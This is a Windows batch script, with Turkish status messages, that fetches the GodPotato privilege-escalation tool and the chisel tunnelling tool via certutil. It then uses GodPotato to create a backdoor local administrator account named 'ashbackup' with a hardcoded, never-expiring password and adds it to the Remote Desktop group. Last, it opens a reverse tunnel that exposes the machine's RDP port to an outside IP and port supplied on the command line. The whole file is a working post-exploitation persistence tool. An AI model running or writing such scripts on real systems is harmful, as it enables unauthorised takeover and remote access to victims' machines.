@echo off
setlocal

if "%~2"=="" (
    echo Kullanim: %~nx0 ^<IP^> ^<PORT^>
    exit /b 1
)

set "IP=%~1"
set "PORT=%~2"
set "USER=ashbackup"
set "PASS=P@ssw0rd!2026"
set "DIR=C:\Windows\Temp"
set "GP=%DIR%\GodPotato-NET4.exe"
set "CH=%DIR%\chisel.exe"

if not exist "%DIR%" mkdir "%DIR%"

if not exist "%GP%" (
    echo [*] GodPotato indiriliyor...
    certutil -urlcache -split -f "https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe" "%GP%"
)

if not exist "%CH%" (
    echo [*] chisel indiriliyor...
    certutil -urlcache -split -f "https://github.com/jpillora/chisel/releases/download/v1.13.1/chisel_1.13.1_windows_amd64.zip" "%DIR%\chisel.zip"
    tar -xf "%DIR%\chisel.zip" -C "%DIR%"
    del "%DIR%\chisel.zip"
)

echo [*] kullanici olusturuluyor: %USER%
"%GP%" -cmd "cmd /c net user %USER% %PASS% /add /expires:never"
"%GP%" -cmd "cmd /c net localgroup administrators %USER% /add"
"%GP%" -cmd "cmd /c net localgroup S-1-5-32-555 %USER% /add"

echo [*] chisel client: %IP%:%PORT% (SYSTEM)
"%GP%" -cmd "cmd /c %CH% client %IP%:%PORT% R:13389:127.0.0.1:3389"
